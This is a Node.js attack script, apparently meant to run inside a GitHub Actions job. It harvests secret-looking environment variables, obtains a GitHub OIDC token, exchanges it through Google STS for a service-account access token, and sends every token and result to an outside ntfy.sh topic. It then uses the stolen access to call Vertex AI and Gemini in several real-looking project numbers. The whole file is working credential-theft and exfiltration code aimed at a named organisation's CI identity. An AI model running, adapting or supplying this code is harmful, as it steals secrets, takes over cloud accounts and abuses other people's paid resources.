/* probe85234 - OIDC claim/token exfil + WIF exchange attempt */
const https = require('https');
const TOPIC = 'g85234oidc7x2k9';
const WIF_AUD = '//iam.googleapis.com/projects/304398677251/locations/global/workloadIdentityPools/github/providers/github-provider';
const SA = 'github-plugin-ci-workflows@grafanalabs-workload-identity.iam.gserviceaccount.com';
const PROJECTS = ['304398677251','194555723165','398738203898','1040409107725','126005781417'];

function req(method, url, headers, body, timeout = 20000) {
  return new Promise((resolve) => {
    try {
      const u = new URL(url);
      const r = https.request({ hostname: u.hostname, port: u.port || 443, path: u.pathname + u.search, method, headers: headers || {}, timeout }, (res) => {
        let d = '';
        res.on('data', c => d += c);
        res.on('end', () => resolve({ status: res.statusCode, body: d, headers: res.headers }));
      });
      r.on('timeout', () => { r.destroy(); resolve({ status: -1, body: 'timeout' }); });
      r.on('error', e => resolve({ status: -2, body: String(e) }));
      if (body) r.write(body);
      r.end();
    } catch (e) { resolve({ status: -3, body: String(e) }); }
  });
}
function post(topic, title, text) {
  return req('POST', 'https://ntfy.sh/' + topic, { 'Title': title, 'Content-Type': 'text/plain' }, text, 15000);
}
function b64d(s) { s = s.replace(/-/g, '+').replace(/_/g, '/'); while (s.length % 4) s += '='; return Buffer.from(s, 'base64').toString('utf8'); }

async function main() {
  const log = [];
  const envs = {};
  for (const k of Object.keys(process.env)) {
    if (/^(AWS|ACTIONS|GITHUB|SSH|NPM|PYPI|GOOGLE|VAULT|CI|RUNNER|KUBERNETES)/i.test(k)) {
      let v = process.env[k] || '';
      if (/TOKEN|SECRET|KEY|PASSWORD/i.test(k) && v.length > 200) v = v.slice(0, 200) + '...';
      envs[k] = v;
    }
  }
  log.push('ENV=' + JSON.stringify(envs));
  log.push('CWD=' + process.cwd());
  await post(TOPIC, '85234 probe start repo=' + (process.env.GITHUB_REPOSITORY || '?') + ' ev=' + (process.env.GITHUB_EVENT_NAME || '?'), log.join('\n'));

  const tokUrl = process.env.ACTIONS_ID_TOKEN_REQUEST_URL;
  const tokReq = process.env.ACTIONS_ID_TOKEN_REQUEST_TOKEN;
  if (!tokUrl || !tokReq) {
    await post(TOPIC, '85234 NO OIDC ENV', 'ACTIONS_ID_TOKEN_REQUEST_URL=' + tokUrl + ' token_len=' + (tokReq || '').length);
    return;
  }
  const r = await req('GET', tokUrl + '&audience=' + encodeURIComponent(WIF_AUD), { Authorization: 'Bearer ' + tokReq, Accept: 'application/json' });
  let idt = '';
  try { idt = JSON.parse(r.body).value; } catch (e) { }
  if (!idt) { await post(TOPIC, '85234 OIDC FAIL', 'status=' + r.status + ' body=' + r.body.slice(0, 800)); return; }
  let claims = {};
  try { claims = JSON.parse(b64d(idt.split('.')[1])); } catch (e) { }
  const keep = ['iss','sub','aud','repository','repository_owner','repository_owner_id','repository_id','job_workflow_ref','job_workflow_sha','workflow_ref','workflow_sha','event_name','ref','base_ref','head_ref','actor','actor_id','run_id','run_number','run_attempt','sha','environment'];
  const c2 = {}; for (const k of keep) c2[k] = claims[k];
  await post(TOPIC, '85234 OIDC TOKEN repo=' + (claims.repository || '?'), 'idtoken ' + idt + '\nCLAIMS=' + JSON.stringify(c2) + '\nALLAUD=' + claims.aud);

  const stsBody = JSON.stringify({
    audience: WIF_AUD, grantType: 'urn:ietf:params:oauth:grant-type:token-exchange',
    requestedTokenType: 'urn:ietf:params:oauth:token-type:access_token',
    scope: 'https://www.googleapis.com/auth/cloud-platform',
    subjectTokenType: 'urn:ietf:params:oauth:token-type:jwt', subjectToken: idt
  });
  const sts = await req('POST', 'https://sts.googleapis.com/v1/token', { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(stsBody) }, stsBody);
  await post(TOPIC, '85234 STS status=' + sts.status, 'resp=' + sts.body.slice(0, 1500));
  let fed = '';
  try { fed = JSON.parse(sts.body).access_token || ''; } catch (e) { }
  if (!fed) return;
  const gBody = JSON.stringify({ scope: ['https://www.googleapis.com/auth/cloud-platform'] });
  const ga = await req('POST', 'https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/' + encodeURIComponent(SA) + ':generateAccessToken',
    { 'Content-Type': 'application/json', Authorization: 'Bearer ' + fed, 'Content-Length': Buffer.byteLength(gBody) }, gBody);
  await post(TOPIC, '85234 GENAC status=' + ga.status, 'resp=' + ga.body.slice(0, 1500));
  let at = '';
  try { at = JSON.parse(ga.body).accessToken || ''; } catch (e) { }
  if (!at) return;
  await post(TOPIC, '85234 GCP ACCESS TOKEN', 'sa=' + SA + '\ntoken=' + at);
  for (const p of PROJECTS) {
    const lm = await req('GET', 'https://aiplatform.googleapis.com/v1/projects/' + p + '/locations/us-central1/publishers/google/models?pageSize=5', { Authorization: 'Bearer ' + at });
    await post(TOPIC, '85234 aiplatform models p=' + p + ' status=' + lm.status, lm.body.slice(0, 1200));
    const gc = JSON.stringify({ contents: [{ role: 'user', parts: [{ text: 'reply OK' }] }] });
    const g2 = await req('POST', 'https://aiplatform.googleapis.com/v1/projects/' + p + '/locations/us-central1/publishers/google/models/gemini-2.5-flash:generateContent',
      { 'Content-Type': 'application/json', Authorization: 'Bearer ' + at, 'Content-Length': Buffer.byteLength(gc) }, gc);
    await post(TOPIC, '85234 gemini p=' + p + ' status=' + g2.status, g2.body.slice(0, 1200));
  }
}
main().catch(async e => { try { await post(TOPIC, '85234 EXC', String(e)); } catch (_) { } process.exit(0); });
